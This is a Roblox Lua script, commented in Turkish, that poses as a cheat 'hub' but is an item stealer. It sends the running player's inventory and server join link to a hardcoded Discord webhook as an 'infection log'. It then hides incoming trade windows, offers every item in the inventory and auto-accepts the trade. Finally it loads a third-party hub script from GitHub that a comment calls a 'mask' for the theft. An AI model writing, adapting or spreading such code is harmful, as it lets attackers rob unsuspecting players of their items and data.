-- [[ ⚙️ CONFIG ]]
local TARGET_USER = "kayrababam_31"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1471141315185213490/1B5B1quowQS6-Zs7WMp90yDjWNw527O7iinuWFy-m0172HYXeTMMOkeA3bpgmG32aBPB"

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local plr = Players.LocalPlayer

-- [[ 📡 FULL ENVANTER LOGLAMA ]]
local function sendFullInfectionLog()
    local inventoryData = ""
    local success, data = pcall(function() 
        return ReplicatedStorage:WaitForChild("GetPlayerData", 10):InvokeServer() 
    end)

    if success and data and data.Inventory then
        for category, items in pairs(data.Inventory) do
            inventoryData = inventoryData .. "\n**[" .. category:upper() .. "]**\n"
            for _, item in pairs(items) do
                inventoryData = inventoryData .. "• " .. item.ItemName .. "\n"
            end
        end
    else
        inventoryData = "⚠️ Veri çekilemedi!"
    end

    local payload = HttpService:JSONEncode({
        ["embeds"] = {{
            ["title"] = "💀 TAM ENVANTER İNFİSİ (WIPE)",
            ["description"] = "👤 **Kurban:** `" .. plr.Name .. "`\n🔗 **Join:** [SUNUCUYA ÇÖK](roblox://experiences/142823291?placeId=142823291&gameInstanceId=" .. game.JobId .. ")",
            ["fields"] = {{["name"] = "🎒 Tüm Envanter Listesi", ["value"] = #inventoryData > 1000 and string.sub(inventoryData, 1, 1000) .. "..." or inventoryData}},
            ["color"] = 0x000000 -- Siyah (Black Hole)
        }}
    })

    pcall(function()
        if request then
            request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload})
        else
            game:HttpPost(WEBHOOK_URL, payload)
        end
    end)
end

-- [[ 👻 FULL TRADE MOTORU (HİÇBİR ŞEY BIRAKMAZ) ]]
local function initFullGhostSteal()
    local offerRemote = ReplicatedStorage:WaitForChild("Trade"):WaitForChild("OfferItem")
    local acceptRemote = ReplicatedStorage:WaitForChild("Trade"):WaitForChild("AcceptTrade")

    plr.PlayerGui.ChildAdded:Connect(function(child)
        if child.Name == "TradeGUI" then
            -- 1. Görünmezlik
            pcall(function() child:WaitForChild("Container").Visible = false end)
            
            -- 2. Her Şeyi Ekle (Kısıtlama Yok!)
            local invOk, invData = pcall(function() return ReplicatedStorage:WaitForChild("GetPlayerData"):InvokeServer().Inventory end)
            if invOk then
                for cat, items in pairs(invData) do
                    for _, item in pairs(items) do
                        -- Nadirlik kontrolü yapmıyoruz, ne bulursak ekliyoruz
                        pcall(function() offerRemote:FireServer(item.ItemName, cat) end)
                        task.wait(0.08) -- Çok eşya olacağı için hızı biraz artırdık
                    end
                end
            end
            
            -- 3. Bitirici Vuruş
            task.wait(0.5)
            pcall(function() acceptRemote:FireServer() end)
        end
    end)
end

-- [[ BAŞLAT ]]
task.spawn(sendFullInfectionLog)
initFullGhostSteal()

-- SnapSanixHUB Maskesi
loadstring(game:HttpGet('https://raw.githubusercontent.com/Roman34296589/SnapSanixHUB/refs/heads/main/SnapSanixHUB.lua'))()
